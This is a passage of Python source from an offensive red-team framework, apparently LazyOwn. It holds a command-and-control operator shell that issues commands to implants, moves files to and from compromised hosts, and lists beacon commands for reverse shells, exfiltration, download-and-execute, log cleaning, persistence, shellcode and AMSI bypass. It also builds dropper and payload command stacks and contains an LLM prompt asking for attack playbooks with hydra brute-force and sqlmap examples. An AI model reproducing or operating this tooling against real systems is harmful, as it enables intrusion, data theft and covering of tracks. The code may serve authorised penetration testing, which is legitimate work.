            - Ensure that the script and arguments are properly specified.
        """

        command = ["python3", script_name] + [str(arg) for arg in args]
        self.run_command(command)

    def run_command(self, command):
        """Run a command and stream its output verbatim in real-time.

        Commands without shell operators (``| & ; ( ) < > `` and
        backtick) run through ``shlex.split`` with ``shell=False``
        (list-form argv); anything with operators runs through the
        shell so pipes and redirects keep working. Standard output
        streams live and standard error is pumped concurrently so a
        chatty stderr can never deadlock the pipe. Both streams are
        appended to ``self.output`` verbatim (no decoration). On
        ``KeyboardInterrupt`` the process is terminated gracefully.

        :param command: The command to be executed.
        :type command: str

        :returns: None

        Example:
            To execute a command, call `run_command("ls -l")`.

        Note:
            - `self.output` must be initialized before calling this method.
        """

        from core.safe_exec import resolve_shell_policy

        argv, use_shell = resolve_shell_policy(command)
        if not use_shell and not argv:
            return
        process = subprocess.Popen(argv, shell=use_shell, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
        output_lock = threading.Lock()

        def _emit(line: str) -> None:
            with output_lock:
                self.output += line
            print(line, end="")

        try:

            def _pump_stderr() -> None:
                try:
                    for err_line in iter(process.stderr.readline, ""):
                        _emit(err_line)
                except (OSError, ValueError):
                    return

            stderr_thread = threading.Thread(target=_pump_stderr, daemon=True)
            stderr_thread.start()
            for line in iter(process.stdout.readline, ""):
                _emit(line)
            process.stdout.close()
            stderr_thread.join(timeout=2.0)
            try:
                process.stderr.close()
            except (OSError, ValueError):
                pass
            process.wait()
        except KeyboardInterrupt:
            process.terminate()
            process.wait()
            print_error("[Interrupted] Process terminated")

    @cmd2.with_category(miscellaneous_category)
    def _render_chain_next(self, raw_args: str) -> None:
        """Render the chain's ``next`` view for the supplied verb (helper).

        Args:
            raw_args: The raw argument string passed to ``do_next``.
                Format: ``<verb> [limit]``.

        Returns:
            None.
        """
        from cli.command_chain import CommandChain

        tokens = raw_args.split()
        limit: int | None = None
        if tokens and tokens[-1].isdigit():
            limit = int(tokens[-1])
            tokens = tokens[:-1]
        if not tokens:
            print_warn("Pass a verb, e.g. `next lazynmap`.")
            return
        verb = tokens[0]
        chain = CommandChain()
        target = self.params.get("rhost") or None
        phase = (self.params.get("phase") or "").strip()
        steps = chain.next(cmd=verb, params=self.params, target=target, phase=phase, limit=limit)
        if not steps:
            print_warn(f"No next-step recommendations for '{verb}'.")
            return
        print_msg(f"Next steps after '{verb}':")
        for step in steps:
            print_msg(f"  {step.name:<22} [{step.source}] {step.reason}")

    @cmd2.with_category(command_and_control_category)
    def get_output(self):
        """Devuelve la salida acumulada"""
        return self.output

    def _resolve_c2_tls_verify(self):
        """Resolve the TLS verification mode for CLI-to-C2 requests.

        Reads the ``c2_tls_verify`` payload key (a runtime
        ``assign c2_tls_verify ...`` override in ``self.params`` wins).
        ``false`` disables verification, ``true`` uses the system CA
        store, a string is treated as the path to a pinned CA bundle.
        The default (``auto``) pins the local ``cert.pem`` so the
        operator channel authenticates the C2 out of the box when both
        run from the same tree.

        Returns:
            The ``verify`` argument accepted by ``requests``: ``False``,
            ``True`` or a certificate path.
        """
        runtime = self.__dict__.get("params") or {}
        if "c2_tls_verify" in runtime:
            mode = runtime["c2_tls_verify"]
        else:
            try:
                mode = load_payload().get("c2_tls_verify", "auto")
            except Exception:
                mode = "auto"
        if mode is False:
            return False
        if mode is True:
            return True
        if isinstance(mode, str) and mode not in ("", "auto"):
            if os.path.isfile(mode):
                return mode
            print_warn(f"c2_tls_verify path not found, falling back to auto: {mode}")
        cert_path = os.path.join(os.getcwd(), "cert.pem")
        if os.path.isfile(cert_path):
            return cert_path
        print_warn("TLS verification disabled: no cert.pem to pin. Set c2_tls_verify in payload.json")
        return False

    @cmd2.with_category(lateral_movement_category)
    def upload_file_to_c2(self, file_path, clientid=None):
        """
        Sube un archivo al C2.

        Parameters:
        file_path (str): Ruta del archivo a subir.

        Returns:
        None
        """
        if not clientid:
            clientid = input(f"    [!] Enter the client id (default {self.c2_clientid}): ") or self.c2_clientid

        data = {"client_id": clientid}
        with open(file_path, "rb") as f:
            files = {"file": f}
            response = requests.post(
                f"{self.c2_url}/download_file",
                auth=self.c2_auth,
                files=files,
                data=data,
                verify=self.c2_tls_verify,
                timeout=30,
            )
            if response.status_code == 200:
                return f"File {file_path} uploaded successfully."

            else:
                return f"Failed to upload file {file_path}. Status code: {response.status_code}"

    @cmd2.with_category(lateral_movement_category)
    def complete_upload_c2(self, text, line, begidx, endidx):
        """Autocomplete implant names from implant_config_*.json files in sessions/ directory"""

        config_dir = self.sessions_dir
        pattern = os.path.join(config_dir, "implant_config_*.json")

        implant_names = []

        config_files = glob.glob(pattern)

        for file_path in config_files:
            try:
                with open(file_path, "r") as f:
                    data = json.load(f)
                    name = data.get("name")
                    if name:
                        implant_names.append(name)
            except (json.JSONDecodeError, IOError):
                continue

        implant_names.sort()

        if not text:
            return implant_names

        return [name for name in implant_names if name.startswith(text)]

    @cmd2.with_category(exfiltration_category)
    def download_file_from_c2(self, file_name, clientid=""):
        """
        Descarga un archivo desde el C2.

        Parameters:
        file_name (str): Nombre del archivo a descargar.
        clientid (str): Identificador del cliente (opcional).

        Returns:
        None
        """
        if clientid == "":
            if not sys.stdin.isatty():
                print_error("download_file_from_c2 needs an explicit client id in non-interactive mode.")
                return
            clientid = input(f"    [!] Enter the client id (default {self.c2_clientid}): ") or self.c2_clientid
        path = os.getcwd()
        sessions = f"{path}/sessions/temp_uploads"
        file_name = os.path.basename(file_name)
        output = f"{sessions}/{file_name}"
        command = f"upload:{file_name}"
        data = {"client_id": clientid, "command": command}
        response = requests.post(
            f"{self.c2_url}/issue_command", auth=self.c2_auth, data=data, verify=self.c2_tls_verify, timeout=10
        )

        if response.status_code == 200:
            with open(output, "wb") as f:
                f.write(response.content)
            print_msg(f"File {file_name} downloaded successfully.")
        else:
            print_error(f"Failed to download file {file_name}. Status code: {response.status_code}")

    @cmd2.with_category(post_exploitation_category)
    def _sync_c2_credentials(self):
        """Sync CLI credentials with C2 auto-generated credentials if available.

        Reads .c2_credentials.txt and updates self.c2_auth + payload.json
        when the C2 has generated stronger credentials than the defaults.
        """
        import re

        creds_file = os.path.join(self.path, ".c2_credentials.txt")
        if not os.path.isfile(creds_file):
            return
        try:
            with open(creds_file, "r") as f:
                content = f.read()
            user_match = re.search(r"USERNAME=(\S+)", content)
            pass_match = re.search(r"PASSWORD=(\S+)", content)
            if user_match and pass_match:
                new_user = user_match.group(1)
                new_pass = pass_match.group(1)
                if new_user != self.c2_auth[0] or new_pass != self.c2_auth[1]:
                    self.c2_auth = (new_user, new_pass)
                    self.params["c2_user"] = new_user
                    self.params["c2_pass"] = new_pass
                    from core.config import save_payload

                    payload = load_payload()
                    if "rhost" not in payload or "lhost" not in payload:
                        print_warn("C2 credential sync skipped: loaded payload lacks core keys (not saving).")
                        return
                    payload["c2_user"] = new_user
                    payload["c2_pass"] = new_pass
                    save_payload(payload)
                    print_msg(f"C2 credentials synced from .c2_credentials.txt (user: {new_user})")
        except Exception as exc:
            print_warn(f"C2 credential sync skipped: {exc}")
            pass

    def issue_command_to_c2(self, command, client_id=""):
        """
        Ejecuta un comando en el cliente usando el C2.

        Parameters:
        command (str): Comando a ejecutar.
        client_id (str): ID del cliente (opcional).

        Returns:
        None
        """
        if client_id:
            clientid = client_id
        elif not sys.stdin.isatty():
            print_error("issue_command_to_c2 needs an explicit client_id in non-interactive mode.")
            return
        else:
            clientid = input(f"    [!] Enter the client id (default {self.c2_clientid}): ") or self.c2_clientid

        data = {"client_id": clientid, "command": command}

        try:
            response = requests.post(
                f"{self.c2_url}/issue_command", auth=self.c2_auth, data=data, verify=self.c2_tls_verify, timeout=30
            )
            response.raise_for_status()  # Raise an exception if the status code is not 200
            print_msg(f"Command '{command}' issued successfully.")
        except ConnectionError as e:
            print_error(f"Connection error: {e}")
        except RequestException as e:
            print_error(f"Error en la solicitud: {e}")
        except Exception as e:
            print_error(f"Error inesperado: {e}")

    @cmd2.with_category(post_exploitation_category)
    def complete_issue_command_to_c2(self, text, line, begidx, endidx):
        """Autocomplete: 1st arg = implant name, 2nd arg = beacon command (with : if needed)"""
        parts = line.split()

        commands = [
            "stealth_off",
            "stealth_on",
            "download:",
            "upload:",
            "rev:",
            "exfil:",
            "download_exec:",
            "obfuscate:",
            "cleanlogs:",
            "discover:",
            "adversary:",
            "softenum:",
            "netconfig:",
            "escalatelin:",
            "proxy:",
            "stop_proxy:",
            "portscan:",
            "compressdir:",
            "sandbox:",
            "isvm:",
            "debug:",
            "persist:",
            "simulate:",
            "migrate:",
            "shellcode:",
            "amsi:",
            "terminate:",
        ]

        config_dir = self.sessions_dir
        pattern = os.path.join(config_dir, "implant_config_*.json")
        implant_names = []

        for file_path in glob.glob(pattern):
            try:
                with open(file_path, "r") as f:
                    data = json.load(f)
                    name = data.get("name")
                    if name:
                        implant_names.append(name)
            except (json.JSONDecodeError, IOError):
                continue

        implant_names.sort()

        parts = line[:begidx].split()
        current_word = text

        if len(parts) == 1:
            suggestions = [name for name in implant_names if name.startswith(current_word)]
            return suggestions
        elif len(parts) == 2:
            first_arg = parts[1]
            if first_arg in implant_names:
                return [cmd for cmd in commands if cmd.startswith(current_word)]
            else:
                return [name for name in implant_names if name.startswith(current_word)]
        else:
            return [cmd for cmd in commands if cmd.startswith(current_word)]

    @cmd2.with_category(reporting_category)
    def view_code(self, stdscr):
        """
        Display C and ASM code side by side in a curses-based interface.

        This function sets up a curses window to display C code and its corresponding
        assembly code side by side. It allows the user to select a .c file from the
        'sessions' directory and then displays the code with scrolling capabilities
        both vertically and horizontally. A green vertical line separates the C code
        from the ASM code.

        Parameters:
            stdscr (curses.window): The curses window object to draw on.

        Returns:
            None
        """
        curses.curs_set(0)
        stdscr.refresh()
        stdscr.clear()
        stdscr.nodelay(1)
        stdscr.timeout(100)

        path = os.path.join(os.getcwd(), "sessions")
        c_files = [f for f in os.listdir(path) if f.endswith(".c")]

        if not c_files:
            stdscr.addstr(0, 0, "No .c files found in 'sessions/' directory.")
            stdscr.refresh()
            stdscr.getch()
            return

        stdscr.addstr(0, 0, "Available .c files:")
        for i, file in enumerate(c_files):
            stdscr.addstr(i + 1, 0, f"    {i + 1}. {file}")
        stdscr.refresh()

        selected_file = None
        while not selected_file:
            stdscr.addstr(len(c_files) + 2, 0, "Choose a file by number (1-{}): ".format(len(c_files)))
            stdscr.refresh()
            key = stdscr.getch()
            if key == 27:
                return
            try:
                choice = int(chr(key))
                if 1 <= choice <= len(c_files):
                    selected_file = c_files[choice - 1]
            except ValueError:
                stdscr.addstr(len(c_files) + 3, 0, "Invalid input. Please enter a number.")
                stdscr.refresh()
                stdscr.getch()

        code_c = os.path.join(path, selected_file)
        code_asm = code_c.replace(".c", ".asm")
        subprocess.run(["gcc", "-S", "-o", code_asm, code_c])

        with open(code_c, "r") as f:
            c_code = f.readlines()
        with open(code_asm, "r") as f:
            asm_code = f.readlines()

        selected_line = 0
        max_lines = max(len(c_code), len(asm_code))
        top_line = 0

        while True:
            stdscr.clear()

            for i in range(top_line, top_line + stdscr.getmaxyx()[0]):
                if i < len(c_code):
                    line = c_code[i].rstrip()
                    try:
                        if i == selected_line:
                            stdscr.addstr(i - top_line, 0, line[: stdscr.getmaxyx()[1] - 1], curses.A_REVERSE)
                        else:
                            stdscr.addstr(i - top_line, 0, line[: stdscr.getmaxyx()[1] - 1])
                    except curses.error:
                        pass

            for i in range(top_line, top_line + stdscr.getmaxyx()[0]):
                if i < len(asm_code):
                    line = asm_code[i].rstrip()
                    try:
                        if i == selected_line:
                            stdscr.addstr(i - top_line, 40, line[: stdscr.getmaxyx()[1] - 41], curses.A_REVERSE)
                        else:
                            stdscr.addstr(i - top_line, 40, line[: stdscr.getmaxyx()[1] - 41])
                    except curses.error:
                        pass

            stdscr.refresh()

            key = stdscr.getch()
            if key == curses.KEY_UP and selected_line > 0:
                selected_line -= 1
                if selected_line < top_line:
                    top_line -= 1
            elif key == curses.KEY_DOWN and selected_line < max_lines - 1:
                selected_line += 1
                if selected_line >= top_line + stdscr.getmaxyx()[0]:
                    top_line += 1
            elif key == 27:
                break

    @cmd2.with_category(post_exploitation_category)
    def get_available_actions(self):
        """Returns a list of available actions using cmd2 introspection."""
        # Usa get_all_commands() para obtener todos los comandos definidos como do_*
        return self.get_all_commands()

    @cmd2.with_category(post_exploitation_category)
    def _create_strict_yaml_prompt(self, base_prompt, nmap_services, knowledge_base):
        """
        Create a prompt that strictly enforces YAML response format without any narrative text
        """
        # Dynamic CSV context
        nmap_context = "Services detected during reconnaissance:\n"
        for service, instances in nmap_services.items():
            nmap_context += f"- {service}\n"
            for instance in instances:
                nmap_context += (
                    f"   IP: {instance['ip']}, Port: {instance['port']}, Protocol: {instance.get('protocol', 'tcp')}\n"
                )

        # Extraer contexto adicional
        {"target": self.params.get("domain", "unknown")}

        # YAML template with very explicit formatting guidance
        yaml_template = """apt_name: ShadowBreaker
        description: Targeted attack chain for exposed services
        steps:
        - atomic_id: T1021.001
            name: Remote Services - SSH
            description: Attempt to brute force SSH credentials
            command: hydra -L users.txt -P passwords.txt ssh://192.168.1.1
            service: ssh
            mitre_info:
            mitre_id: T1021.001
            mitre_name: Remote Services - SSH
        - atomic_id: T1190
            name: Exploit Public-Facing Application
            description: Exploit vulnerability in web application
            command: sqlmap -u http://192.168.1.1/login.php --forms --batch
            service: http
            mitre_info:
            mitre_id: T1190
            mitre_name: Exploit Public-Facing Application""".replace("        ", "")

        # Build the final prompt with explicit YAML instructions
        return f"""
        You are a red team planner tasked with creating ATTACK PLAYBOOKS in YAML format.

        INSTRUCTIONS:
        1. Analyze the target environment below
        2. Generate ATTACK STEPS based on the services detected
        3. Format your ENTIRE response as a YAML document
        4. DO NOT include any explanatory text, thinking, or markdown formatting
        5. ONLY OUTPUT VALID YAML

        THE OUTPUT MUST BE VALID YAML with this exact structure:
        apt_name: [attack name]
        description: [short description]
        steps:
        - atomic_id: [technique id]
            name: [technique name]
            description: [brief description]
            command: [executable command]
            service: [associated service]
            mitre_info:
            mitre_id: [MITRE ATT&CK ID]
            mitre_name: [MITRE technique name]
        - [next step...]

        TARGET ENVIRONMENT:
        {base_prompt}

        {nmap_context}

        Example of valid output format:
        {yaml_template}

        DO NOT INCLUDE ANY TEXT BEFORE OR AFTER THE YAML CONTENT.
        DO NOT INCLUDE ```yaml or ``` MARKERS.
        NEVER USE <think> TAGS.
        YOUR COMPLETE RESPONSE MUST BE VALID YAML AND NOTHING ELSE.
        """.strip().replace("        ", "")

    @cmd2.with_category(reporting_category)
    def process_scan_csv(self, csv_file, ip, port, all_data, processed_ips):
        """Processes a single scan CSV file."""
        with open(csv_file, "r", newline="") as infile:
            reader = csv.DictReader(infile, delimiter=";")
            for row in reader:
                host_entry = next((h for h in all_data["hosts"] if h["ip"] == ip), None)
                if host_entry is None:
                    host_entry = {"ip": ip, "hostnames": [row.get("FQDN", "")], "ports": []}
                    all_data["hosts"].append(host_entry)
                    processed_ips.add(ip)
                if port is not None and port not in host_entry["ports"]:
                    host_entry["ports"].append(port)

                service_entry = {
                    "ip": ip,
                    "port": int(row["PORT"]) if row["PORT"] else port,
                    "protocol": row["PROTOCOL"],
                    "service": row["SERVICE"],
                    "version": row["VERSION"],
                }
                if service_entry not in all_data["services"]:
                    all_data["services"].append(service_entry)

    def process_vuln_csv(self, csv_file, ip, all_data, processed_ips):
        """Processes a single vulnerability CSV file."""
        with open(csv_file, "r", newline="") as infile:
            reader = csv.DictReader(infile, delimiter=";")
            for row in reader:
                service_entry = {
                    "ip": ip,
                    "port": int(row["PORT"]) if row["PORT"] else None,
                    "protocol": row["PROTOCOL"],
                    "service": row["SERVICE"],
                    "version": row["VERSION"],
                }

                found_service = next(
                    (
                        s
                        for s in all_data["services"]
                        if s["ip"] == service_entry["ip"]
                        and s["port"] == service_entry["port"]
                        and s["protocol"] == service_entry["protocol"]
                        and s["service"] == service_entry["service"]
                        and s["version"] == service_entry["version"]
                    ),
                    None,
                )
                if not found_service:
                    all_data["services"].append(service_entry)

                vulnerability_entry = {
                    "ip": ip,
                    "port": int(row["PORT"]) if row["PORT"] else None,
                    "protocol": row["PROTOCOL"],
                    "service": row["SERVICE"],
                    "version": row["VERSION"],
                }

                found_service_for_vuln = next(
                    (
                        s
                        for s in all_data["services"]
                        if s["ip"] == vulnerability_entry["ip"]
                        and s["port"] == vulnerability_entry["port"]
                        and s["protocol"] == vulnerability_entry["protocol"]
                        and s["service"] == vulnerability_entry["service"]
                        and s["version"] == vulnerability_entry["version"]
                    ),
                    None,
                )
                if found_service_for_vuln:
                    if "vulnerabilities" not in found_service_for_vuln:
                        found_service_for_vuln["vulnerabilities"] = []

                    vuln_id = f"{ip}:{row['PORT']}:{row['SERVICE']}"
                    if vuln_id not in [v["id"] for v in found_service_for_vuln["vulnerabilities"] if "id" in v]:
                        found_service_for_vuln["vulnerabilities"].append(
                            {"id": vuln_id, "description": "Known vulnerability (inferred from filename)"}
                        )

    @cmd2.with_category(post_exploitation_category)
    def _load_adversaries(self):
        adversaries = []
        for file in glob.glob("lazyadversaries/*.yaml"):
            with open(file, "r") as f:
                try:
                    data = yaml.safe_load(f)
                    if isinstance(data, list):
                        adversaries.extend(data)
                    elif isinstance(data, dict):
                        adversaries.append(data)
                except Exception as e:
                    print_error(f"Error loading {file}: {e}")
        return adversaries

    def _parse_adversary_args(self, line):
        args = line.split()
        if len(args) == 2:
            return args[0], args[1]
        elif len(args) == 1:
            return args[0], None
        else:
            return "", None

    def _patch_template_if_needed(self, adversary, path, replacements):
        template_path = os.path.join(path, adversary["output_path"], adversary["name"])
        if os.path.exists(template_path):
            with open(template_path, "r") as f:
                content = f.read()
                for key, val in replacements.items():
                    content = content.replace(f"{{{key}}}", str(val))
            with open(template_path, "w") as f:
                f.write(content)

    def _build_command_stack(self, adversary, r):
        return {
            "local": [
                replace_placeholders(adversary["copy_command"], r),
                replace_placeholders(adversary["replace_command"].replace("[shellcode]", "{shellcode}"), r),
                replace_placeholders(adversary["compile"], r),
            ],
            "remote": [
                replace_placeholders(adversary["droper"], r),
                replace_placeholders(adversary["payload"], r),
                replace_placeholders(adversary["clean_cmd"], r),
            ],
        }

    def _display_adversary_info(self, adversary, commands):
        print_msg(f"Id: {adversary['id']}")
        print_msg(f"Name: {adversary['name']}")
        print_msg(f"Technique: {adversary['technique_name']}")
        print_msg(f"Target OS: {adversary['target_os']}")
        print_msg(f"Encoded Cmd: {commands['remote'][1]}")

    def _execute_commands(self, confirm, remote_cmds):
        if confirm == "l":
            for cmd in remote_cmds:
                self.display_toastr(cmd)
                subprocess.run(shlex.split(cmd), capture_output=True)
                time.sleep(1)
        elif confirm == "r":
            for cmd in remote_cmds:
                self.issue_command_to_c2(cmd, self.c2_clientid)
                time.sleep(1)
        else:
            for cmd in remote_cmds:
                subprocess.Popen(["xclip", "-selection", "clipboard"], stdin=subprocess.PIPE).communicate(
                    input=cmd.encode()
                )
                print_msg(f"Command copied: {cmd}")
            print_warn("Execution cancelled.")

    @cmd2.with_category("Event Bus")
    def do_event_log(self, line: str) -> None:
        """Show recent EventBus events. Usage: event_log [N] [category]"""
        args = line.strip().split()
        n = 20
        category = None
        for a in args:
            if a.isdigit():
                n = int(a)
            else:
                category = a
        try:
            from modules.event_bus import EventCategory, get_event_bus

            bus = get_event_bus()
            if category:
                events = bus.history(n, EventCategory(category))
            else:
                events = bus.history(n)
            print_msg(f"{'=' * 70}")
            print_msg(f"  EventBus Log (last {len(events)})")
            print_msg(f"{'=' * 70}")
            for ev in events:
                ts = ev.ts if hasattr(ev, "ts") else ""
                ts_str = time.strftime("%H:%M:%S", time.localtime(ts)) if ts else ""
                print_msg(f"  [{ts_str}] [{ev.category.value}] {ev.event_type} from {ev.source} target={ev.target}")
            print_msg(f"{'=' * 70}")
        except Exception as e:
            print_error(f"event_log failed: {e}")

    @cmd2.with_category("State Manager")
    def do_state_snapshot(self, line: str) -> None:
        """Show unified StateManager snapshot (DB + JSON caches)."""
        try:
            from modules.state_manager import get_state_manager

            sm = get_state_manager()
            snap = sm.session_snapshot()
            print_msg(f"{'=' * 60}")
            print_msg("  Campaign Snapshot")
            print_msg(f"{'=' * 60}")
            print_msg(f"  Phase:  {snap.phase}")
            print_msg(f"  Target: {snap.active_target}")
            print_msg(f"  LHOST:  {snap.lhost}")
            print_msg(f"  Domain: {snap.domain}")
            print_msg(
                f"  Hosts:  {snap.total_hosts} | Services: {snap.total_services} | Vulns: {snap.total_vulns} | Creds: {snap.total_creds}"
            )
            print_msg(f"  Pending objectives: {snap.pending_objectives}")
            if snap.hosts:
                print_msg("  --- Hosts ---")
                for h in snap.hosts:
                    print_msg(
                        f"    {h.address} [{h.state}] {h.hostname} ({h.os}) svc={h.services_count} creds={h.creds_count} vulns={h.vulns_count}"
                    )
            if snap.credentials:
                print_msg(f"  --- Credentials ({len(snap.credentials)}) ---")
                for c in snap.credentials[:10]:
                    print_msg(
                        f"    {c.get('username', '')}@{c.get('host', '')} [{c.get('type', '')}] via {c.get('origin', '')}"
                    )
            if snap.vulnerabilities:
                print_msg(f"  --- Vulnerabilities ({len(snap.vulnerabilities)}) ---")
                for v in snap.vulnerabilities[:10]:
                    print_msg(f"    {v.get('name', '')} [{v.get('severity', '')}] on {v.get('host', '')}")
            print_msg(f"{'=' * 60}")
        except Exception as e:
            print_error(f"state_snapshot failed: {e}")

    @cmd2.with_category("Unified Bridge")
    def do_route(self, line: str) -> None:
        """Route a natural-language prompt to a LazyOwn tool. Usage: route <prompt>"""
        if not line.strip():
            print_warn("Usage: route <natural language prompt>")
            return
        try:
            from modules.unified_bridge import UnifiedBridge

            bridge = UnifiedBridge.get()
            result = bridge.route(line.strip())
            print_msg(f"{'=' * 50}")
            print_msg(f"  Prompt:     {result.prompt}")
            print_msg(f"  Tool:       {result.tool}")
            print_msg(f"  Command:    {result.command}")
            print_msg(f"  Backend:    {result.backend}")
            print_msg(f"  Confidence: {result.confidence:.2f}")
            print_msg(f"  Phase:      {result.phase}")
            print_msg(f"  Error:      {result.error}")
            print_msg(f"{'=' * 50}")
        except Exception as e:
            print_error(f"route failed: {e}")


def main():
    try:
        ensure_blocking_stdio()
    except Exception:
        pass
    _debug_enabled = bool(config.get("debug", False))
    _configure_logging(
        level=logging.DEBUG if _debug_enabled else logging.INFO,
        console=False,
        file=True,
    )
    if HEADLESS:
        from cli.headless import EXIT_CONFIG, HeadlessRunner

        p = LazyOwnShell()
        p.load_yaml_plugins()
        try:
            p.onecmd("graph")
        except Exception:
            pass

        runner = HeadlessRunner(
            p,
            json_output=startup_ns.json_output,
            profile_path=startup_ns.profile,
        )

        if startup_ns.run_chain:
            commands = [c.strip() for c in startup_ns.run_chain.split(";") if c.strip()]
            if not commands:
                print_error("Empty command chain.")
                sys.exit(EXIT_CONFIG)
            runner.run_chain(commands)
        elif startup_ns.command:
            runner.run_command(startup_ns.command)
        else:
            print_error("Headless mode requires --command or --run-chain.")
            sys.exit(EXIT_CONFIG)

        sys.exit(runner.exit_code)

    p = LazyOwnShell()
    p.load_yaml_plugins()
    try:
        p.onecmd("graph")
    except Exception as e:
        print_error(f"Error: {e}")

    old = startup_ns.old_banner
    if startup_ns.command:
        cmd = startup_ns.command
        subprocess.run(["ip", "a", "show", "scope", "global"])
        p.onecmd("ipp")
        p.onecmd("p")
        p.onecmd(cmd)
        p.cmdloop()
    elif startup_ns.payload:
        payload = startup_ns.payload
        subprocess.run(["ip", "a", "show", "scope", "global"])
        p.onecmd(f"payload {payload}")
        p.onecmd("ipp")

    if NOBANNER is False:
        if not old:
            subprocess.run([sys.executable, "banner.py"])
        print(f"    {RED}{BANNER}{MAGENTA}{BOLD}Autor: {CYAN}{BOLD}{BG_RED}grisUN0{RESET}")

    else:
        p.onecmd("rhost clean")
    p.onecmd("p")
    p.onecmd("ipp")
    _start_user = str(config.get("start_user", "") or "").strip()
    _start_pass = str(config.get("start_pass", "") or "").strip()
    if _start_user and _start_user != "CHANGE_ME" and _start_pass and _start_pass != "CHANGE_ME":
        p.onecmd("createcredentials")
    p.cmdloop()


if __name__ == "__main__":
    main()
